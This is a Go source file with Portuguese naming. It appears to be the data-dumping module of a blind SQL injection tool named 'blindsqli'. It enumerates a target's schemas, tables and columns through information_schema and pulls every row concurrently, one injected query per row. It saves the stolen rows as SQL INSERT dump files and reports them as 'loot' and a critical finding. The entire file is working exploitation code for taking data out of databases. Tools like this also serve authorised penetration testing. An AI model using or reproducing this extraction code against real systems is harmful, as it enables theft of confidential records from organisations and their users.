package main

import (
	"fmt"
	"os"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"
)

const sepCol = "\x1f"

const marcaNulo = "\x00NULL\x00"

type coluna struct {
	Nome string
	Tipo string
}

type tabela struct {
	Schema  string
	Nome    string
	Colunas []coluna
	Linhas  [][]string
	Total   int
	Erro    string
}

func (t tabela) arquivo() string {
	limpa := func(s string) string {
		return strings.Map(func(r rune) rune {
			if r >= 'a' && r <= 'z' || r >= 'A' && r <= 'Z' || r >= '0' && r <= '9' || r == '_' || r == '-' {
				return r
			}
			return '_'
		}, s)
	}
	return limpa(t.Schema) + "." + limpa(t.Nome) + ".dump"
}

func aspaSQL(s string) string { return aspas(s) }

func crase(s string) string { return "`" + strings.ReplaceAll(s, "`", "``") + "`" }

var schemasDeSistema = map[string]bool{
	"mysql": true, "information_schema": true, "performance_schema": true, "sys": true,
}

func (r *runner) listaTexto(exprConcat string, contarExpr, itemExpr string) ([]string, error) {
	s, _, err := r.texto(exprConcat)
	if err != nil {
		return nil, err
	}
	if len(s) < 1000 {
		return strings.Split(s, ","), nil
	}
	aviso("[!] GROUP_CONCAT perto do teto (%d bytes) — enumerando item a item\n", len(s))
	n, err := r.inteiro(contarExpr, 4096)
	if err != nil {
		return nil, err
	}
	out := make([]string, n)
	var wg sync.WaitGroup
	for i := 0; i < n; i++ {
		wg.Add(1)
		go func(idx int) {
			defer wg.Done()
			v, _, err := r.texto(strings.ReplaceAll(itemExpr, "{i}", strconv.Itoa(idx)))
			if err == nil {
				out[idx] = v
			}
		}(i)
	}
	wg.Wait()
	return out, nil
}

func (r *runner) schemas(todos bool) ([]string, error) {
	if !todos {
		s, _, err := r.texto("SELECT DATABASE()")
		if err != nil {
			return nil, err
		}
		return []string{s}, nil
	}
	lista, err := r.listaTexto(
		"SELECT GROUP_CONCAT(schema_name) FROM information_schema.schemata",
		"SELECT COUNT(*) FROM information_schema.schemata",
		"SELECT schema_name FROM information_schema.schemata ORDER BY schema_name LIMIT {i},1")
	if err != nil {
		return nil, err
	}
	var out []string
	for _, s := range lista {
		if s = strings.TrimSpace(s); s != "" && !schemasDeSistema[s] {
			out = append(out, s)
		}
	}
	sort.Strings(out)
	return out, nil
}

func (r *runner) tabelasDe(schema string) ([]string, error) {
	q := aspaSQL(schema)
	lista, err := r.listaTexto(
		"SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema="+q,
		"SELECT COUNT(*) FROM information_schema.tables WHERE table_schema="+q,
		"SELECT table_name FROM information_schema.tables WHERE table_schema="+q+" ORDER BY table_name LIMIT {i},1")
	if err != nil {
		return nil, err
	}
	var out []string
	for _, t := range lista {
		if t = strings.TrimSpace(t); t != "" {
			out = append(out, t)
		}
	}
	return out, nil
}

func (r *runner) colunasDe(schema, tab string) ([]coluna, error) {
	qs, qt := aspaSQL(schema), aspaSQL(tab)
	onde := "WHERE table_schema=" + qs + " AND table_name=" + qt
	lista, err := r.listaTexto(
		"SELECT GROUP_CONCAT(CONCAT(column_name,'|',data_type) ORDER BY ordinal_position) FROM information_schema.columns "+onde,
		"SELECT COUNT(*) FROM information_schema.columns "+onde,
		"SELECT CONCAT(column_name,'|',data_type) FROM information_schema.columns "+onde+" ORDER BY ordinal_position LIMIT {i},1")
	if err != nil {
		return nil, err
	}
	var out []coluna
	for _, item := range lista {
		nome, tipo, _ := strings.Cut(strings.TrimSpace(item), "|")
		if nome == "" {
			continue
		}
		out = append(out, coluna{Nome: nome, Tipo: tipo})
	}
	return out, nil
}

func exprLinha(cols []coluna) string {
	partes := make([]string, 0, len(cols))
	for _, c := range cols {
		ref := crase(c.Nome)
		var v string
		switch strings.ToLower(c.Tipo) {
		case "blob", "mediumblob", "longblob", "tinyblob", "binary", "varbinary":
			v = "CONCAT('0x',HEX(" + ref + "))"
		default:
			v = "CAST(" + ref + " AS CHAR)"
		}
		partes = append(partes, "IFNULL("+v+","+aspaSQL(marcaNulo)+")")
	}
	return "CONCAT_WS(" + aspaSQL(sepCol) + "," + strings.Join(partes, ",") + ")"
}

func (r *runner) dumpTabela(schema, nome string) tabela {
	t := tabela{Schema: schema, Nome: nome}

	cols, err := r.colunasDe(schema, nome)
	if err != nil {
		t.Erro = "colunas: " + err.Error()
		return t
	}
	if len(cols) == 0 {
		t.Erro = "nenhuma coluna legível (sem privilégio?)"
		return t
	}
	t.Colunas = cols

	alvo := crase(schema) + "." + crase(nome)
	total, err := r.inteiro("SELECT COUNT(*) FROM "+alvo, 1<<20)
	if err != nil {
		t.Erro = "contagem: " + err.Error()
		return t
	}
	t.Total = total

	n := total
	if r.cfg.maxRows > 0 && n > r.cfg.maxRows {
		n = r.cfg.maxRows
		aviso("[!] %s.%s: %d linhas, extraindo as %d primeiras (-max-rows)\n", schema, nome, total, n)
	}
	if n == 0 {
		return t
	}

	ordem := " ORDER BY 1"
	if r.cfg.semOrdem {
		ordem = ""
	}
	expr := exprLinha(cols)

	linhas := make([]string, n)
	erros := make([]string, n)
	var wg sync.WaitGroup
	porta := make(chan struct{}, r.cfg.conc)
	for i := 0; i < n; i++ {
		wg.Add(1)
		go func(idx int) {
			defer wg.Done()
			porta <- struct{}{}
			defer func() { <-porta }()
			q := fmt.Sprintf("SELECT %s FROM %s%s LIMIT %d,1", expr, alvo, ordem, idx)
			s, _, err := r.texto(q)
			if err != nil {
				erros[idx] = err.Error()
				return
			}
			linhas[idx] = s
		}(i)
	}
	wg.Wait()

	for i := 0; i < n; i++ {
		if erros[i] != "" {
			if t.Erro == "" {
				t.Erro = fmt.Sprintf("linha %d: %s", i, erros[i])
			}
			continue
		}
		t.Linhas = append(t.Linhas, strings.Split(linhas[i], sepCol))
	}
	return t
}

func escreveDump(caminho string, t tabela, origem string) error {
	var b strings.Builder
	fmt.Fprintf(&b, "-- blindsqli dump\n")
	fmt.Fprintf(&b, "-- origem:   %s\n", origem)
	fmt.Fprintf(&b, "-- tabela:   %s.%s\n", t.Schema, t.Nome)
	fmt.Fprintf(&b, "-- colunas:  %d\n", len(t.Colunas))
	fmt.Fprintf(&b, "-- linhas:   %d extraída(s) de %d\n", len(t.Linhas), t.Total)
	fmt.Fprintf(&b, "-- gerado:   %s\n", time.Now().Format(time.RFC3339))
	if t.Erro != "" {
		fmt.Fprintf(&b, "-- INCOMPLETO: %s\n", t.Erro)
	}
	b.WriteString("--\n\n")

	nomes := make([]string, len(t.Colunas))
	for i, c := range t.Colunas {
		nomes[i] = crase(c.Nome)
		fmt.Fprintf(&b, "-- %-28s %s\n", c.Nome, c.Tipo)
	}
	b.WriteString("\n")

	for _, linha := range t.Linhas {
		vals := make([]string, 0, len(nomes))
		for i := range nomes {
			if i >= len(linha) {
				vals = append(vals, "NULL")
				continue
			}
			if linha[i] == marcaNulo {
				vals = append(vals, "NULL")
				continue
			}
			vals = append(vals, "'"+escapaSQL(linha[i])+"'")
		}
		fmt.Fprintf(&b, "INSERT INTO %s.%s (%s) VALUES (%s);\n",
			crase(t.Schema), crase(t.Nome), strings.Join(nomes, ","), strings.Join(vals, ","))
	}
	return os.WriteFile(caminho, []byte(b.String()), 0o600)
}

func escapaSQL(s string) string {
	var b strings.Builder
	for i := 0; i < len(s); i++ {
		switch c := s[i]; c {
		case '\'':
			b.WriteString("\\'")
		case '\\':
			b.WriteString("\\\\")
		case '\n':
			b.WriteString("\\n")
		case '\r':
			b.WriteString("\\r")
		case 0:
			b.WriteString("\\0")
		default:
			b.WriteByte(c)
		}
	}
	return b.String()
}

func (r *runner) alvosDoDump() ([][2]string, error) {
	var alvos [][2]string
	vistos := map[string]bool{}
	add := func(s, t string) {
		k := s + "." + t
		if !vistos[k] {
			vistos[k] = true
			alvos = append(alvos, [2]string{s, t})
		}
	}

	atual := ""
	precisaAtual := false
	for _, t := range r.cfg.dumpTables {
		if !strings.Contains(t, ".") {
			precisaAtual = true
		}
	}
	if precisaAtual || r.cfg.dumpAtual {
		s, _, err := r.texto("SELECT DATABASE()")
		if err != nil {
			return nil, err
		}
		atual = s
	}

	for _, t := range r.cfg.dumpTables {
		if s, nome, ok := strings.Cut(t, "."); ok {
			add(s, nome)
		} else {
			add(atual, t)
		}
	}

	var schemas []string
	schemas = append(schemas, r.cfg.dumpDBs...)
	if r.cfg.dumpAtual && atual != "" {
		schemas = append(schemas, atual)
	}
	if r.cfg.dumpTudo {
		todos, err := r.schemas(true)
		if err != nil {
			return nil, err
		}
		schemas = append(schemas, todos...)
	}

	for _, s := range schemas {
		tabs, err := r.tabelasDe(s)
		if err != nil {
			aviso("[!] %s: %v\n", s, err)
			continue
		}
		for _, t := range tabs {
			add(s, t)
		}
	}
	return alvos, nil
}

func (r *runner) executaDump() int {
	alvos, err := r.alvosDoDump()
	if err != nil {
		aviso("[!] não foi possível listar os alvos do dump: %v\n", err)
		return 0
	}
	if len(alvos) == 0 {
		aviso("[!] nenhuma tabela para extrair\n")
		return 0
	}
	aviso("[*] %d tabela(s) para extrair\n", len(alvos))

	destino := r.cfg.saida
	umArquivoSo := len(alvos) == 1
	if destino == "" {
		base := "dump-" + hostDaURL(r.cfg.rawURL)
		if umArquivoSo {
			destino = base + "-" + tabela{Schema: alvos[0][0], Nome: alvos[0][1]}.arquivo()
		} else {
			destino = base
		}
	}
	if umArquivoSo && !strings.HasSuffix(destino, ".dump") && !r.cfg.saidaEhPasta {
		if fi, err := os.Stat(destino); err == nil && fi.IsDir() {
			umArquivoSo = false
		} else {
			destino += ".dump"
		}
	}
	if !umArquivoSo {
		if err := os.MkdirAll(destino, 0o700); err != nil {
			aviso("[!] não foi possível criar %s: %v\n", destino, err)
			return 0
		}
	}

	var indice strings.Builder
	fmt.Fprintf(&indice, "# dump de %s\n\n", r.cfg.rawURL)
	fmt.Fprintf(&indice, "| arquivo | tabela | colunas | linhas | de |\n|---|---|---:|---:|---:|\n")

	n := 0
	for _, a := range alvos {
		t := r.dumpTabela(a[0], a[1])
		caminho := destino
		if !umArquivoSo {
			caminho = filepath.Join(destino, t.arquivo())
		}
		if err := escreveDump(caminho, t, r.cfg.rawURL); err != nil {
			aviso("[!] %s: %v\n", caminho, err)
			continue
		}
		n++
		info, _ := os.Stat(caminho)
		var bytes int64
		if info != nil {
			bytes = info.Size()
		}
		estado := ""
		if t.Erro != "" {
			estado = "  [INCOMPLETO: " + t.Erro + "]"
		}
		humano("%-46s %4d linha(s) de %-6d %s%s\n", t.Schema+"."+t.Nome, len(t.Linhas), t.Total, caminho, estado)
		aviso("[+] %s.%s → %s (%d linha(s))\n", t.Schema, t.Nome, caminho, len(t.Linhas))
		fmt.Fprintf(&indice, "| %s | %s.%s | %d | %d | %d |\n",
			filepath.Base(caminho), t.Schema, t.Nome, len(t.Colunas), len(t.Linhas), t.Total)

		prev := ""
		if len(t.Linhas) > 0 {
			prev = strings.Join(t.Linhas[0], " | ")
			if len(prev) > 160 {
				prev = prev[:160] + "…"
			}
		}
		emit("loot", ev{
			"path": caminho, "key": t.Schema + "." + t.Nome,
			"preview": prev, "bytes": int(bytes),
		})
	}

	if !umArquivoSo {
		idx := filepath.Join(destino, "00-INDICE.md")
		_ = os.WriteFile(idx, []byte(indice.String()), 0o600)
		aviso("[*] índice em %s\n", idx)
	}
	if n > 0 {
		emit("finding", ev{
			"ftype": "sqli-dump", "sev": "crit",
			"title":  fmt.Sprintf("%d tabela(s) extraída(s) por SQL injection cega", n),
			"detail": "dump gravado em " + destino + "; a injeção dá leitura de dado, não só de metadado",
			"url":    r.cfg.rawURL,
			"alvo":   destino,
		})
	}
	return n
}

func hostDaURL(u string) string {
	s := u
	if i := strings.Index(s, "://"); i >= 0 {
		s = s[i+3:]
	}
	if i := strings.IndexAny(s, "/:?"); i >= 0 {
		s = s[:i]
	}
	if s == "" {
		return "alvo"
	}
	return s
}
